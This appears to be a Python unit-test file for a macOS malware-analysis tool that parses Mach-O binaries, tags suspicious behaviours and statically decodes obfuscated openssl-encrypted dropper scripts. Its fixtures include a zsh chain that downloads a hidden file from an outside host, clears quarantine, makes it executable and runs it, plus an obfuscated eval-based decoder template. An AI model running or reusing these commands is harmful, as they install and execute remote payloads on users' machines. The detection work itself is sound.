import gzip
import hashlib
import struct
import tempfile
import unittest
from pathlib import Path

from macdfir_sidecar.reverse_worker import analyze_macho, analyze_shell_script_behavior, kind_for, macho_behavior_tags, static_decode_openssl_shell_payloads


def thin_macho64() -> bytes:
    header = struct.pack('<IIIIIIII', 0xFEEDFACF, 0x01000007, 3, 2, 2, 72, 0x200001, 0)
    name = b'/usr/lib/libSystem.B.dylib\x00'
    load_dylib = struct.pack('<IIIIII', 0xC, 56, 24, 0, 2, 0) + name.ljust(32, b'\x00')
    symtab = struct.pack('<IIIIII', 0x2, 24, 0, 0, 0, 0)
    return header + load_dylib + symtab


class ReverseMachOScriptTests(unittest.TestCase):
    def test_kind_and_macho_metadata(self):
        data = thin_macho64()
        self.assertEqual(kind_for(Path('payload'), data), 'macho')
        info = analyze_macho(data)
        self.assertEqual(info['macho_format'], 'thin')
        self.assertEqual(info['architecture_count'], 1)
        arch = info['architectures'][0]
        self.assertEqual(arch['cpu_type'], 'x86_64')
        self.assertEqual(arch['filetype'], 'executable')
        self.assertIn('/usr/lib/libSystem.B.dylib', arch['dylib_names'])

    def test_macho_behavior_tags(self):
        info = {'universal_binary': True, 'architecture_names': ['arm64', 'x86_64'], 'max_section_entropy': 7.8, 'dylib_names': ['/usr/lib/libSystem.B.dylib'], 'undefined_import_count': 7}
        tags = macho_behavior_tags(['/Library/LaunchDaemons/com.apple.test.plist', 'Telegram Data', '/api/feed/register'], info)
        for expected in ('universal_x86_arm64_binary', 'high_entropy_or_packed_section', 'low_import_surface_possible_packed_or_statically_linked', 'launchd_persistence_reference', 'credential_or_data_collection_reference', 'stealer_c2_api_path_reference'):
            self.assertIn(expected, tags)

    def test_shell_script_behavior_extracts_amos_chain(self):
        script = b'''#!/bin/zsh
u=$(printf 'https://node-slate.com/api/metrics/run?event=pasted')
curl -fsS -X POST -H 'user: abc' "$u"
curl -o /tmp/.hkitfxme https://kernel-87.com/cleaner3/update && xattr -c /tmp/.hkitfxme && chmod +x /tmp/.hkitfxme && /tmp/.hkitfxme
'''
        rows = analyze_shell_script_behavior(Path('initial-download.txt'), script, 'initial-download.txt')
        self.assertEqual(len(rows), 1)
        row = rows[0]
        self.assertIn('curl_download_to_hidden_or_tmp_file', row['behaviors'])
        self.assertIn('xattr_clear_quarantine_or_metadata', row['behaviors'])
        self.assertIn('chmod_executable_drop', row['behaviors'])
        self.assertIn('custom_http_headers_or_c2_tokens', row['behaviors'])
        self.assertIn('https://kernel-87.com/cleaner3/update', row['urls'])
        self.assertIn('/tmp/.hkitfxme', row['tmp_paths'])
        self.assertIn('Do not execute', row['manual_next_step'])

    def test_static_openssl_shell_payload_decodes_without_execution(self):
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        plaintext = b"#!/bin/zsh\ncurl -o /tmp/.stage https://example.test/update && xattr -c /tmp/.stage && chmod +x /tmp/.stage\n"
        key = hashlib.md5(b"10521").digest()
        iv = bytes(16)
        cipher = Cipher(algorithms.AES(key), modes.CTR(iv))
        encrypted = cipher.encryptor().update(gzip.compress(plaintext))
        hexpack = encrypted.hex()
        a, b, c = hexpack[:160], hexpack[160:320], hexpack[320:]
        script = f"""#!/bin/zsh
_channel="weekly"
_flavor="auto"
_fanout=133
_page_size=68
_kb=$(( ( ${{#_channel}} + $_fanout ) * ( ${{#_flavor}} + $_page_size ) % 70001 + 513 ))
nakn8=$(printf '\\155\\144\\065')
jefkf=$(printf '\\170\\170\\144')
rl11='ope'
eldc='nssl'
vozhx=$(printf '\\147\\165\\156\\172\\151\\160')
_pack=( "{a}" "{b}" "{c}" )
_k=$(printf '%s' "$_kb" | ${{nakn8}})
_r=$(printf '%s' "${{_pack[@]}}" | ${{jefkf}} -r -p | ${{rl11}}${{eldc}} enc -d -aes-128-ctr -K "$_k" -iv 00000000000000000000000000000000 | ${{vozhx}})
eval "${{_r}}"
"""
        with tempfile.TemporaryDirectory() as td:
            rows, _resolved = static_decode_openssl_shell_payloads(script, Path(td), 'dropper.txt')
            self.assertEqual(len(rows), 1, rows)
            row = rows[0]
            self.assertEqual(row['kind'], 'shell_static_decoded_payload')
            export = Path(row['export_path'])
            self.assertEqual(export.read_bytes(), plaintext)
            key_export = Path(row['key_export_path'])
            self.assertEqual(key_export.stat().st_mode & 0o777, 0o600)
            self.assertIn('Controlled malware-analysis key material', key_export.read_text())
            behavior = analyze_shell_script_behavior(export, plaintext, 'dropper.txt::decoded')
            self.assertIn('https://example.test/update', behavior[0]['urls'])
            self.assertIn('curl_download_to_hidden_or_tmp_file', behavior[0]['behaviors'])


if __name__ == '__main__':
    unittest.main()
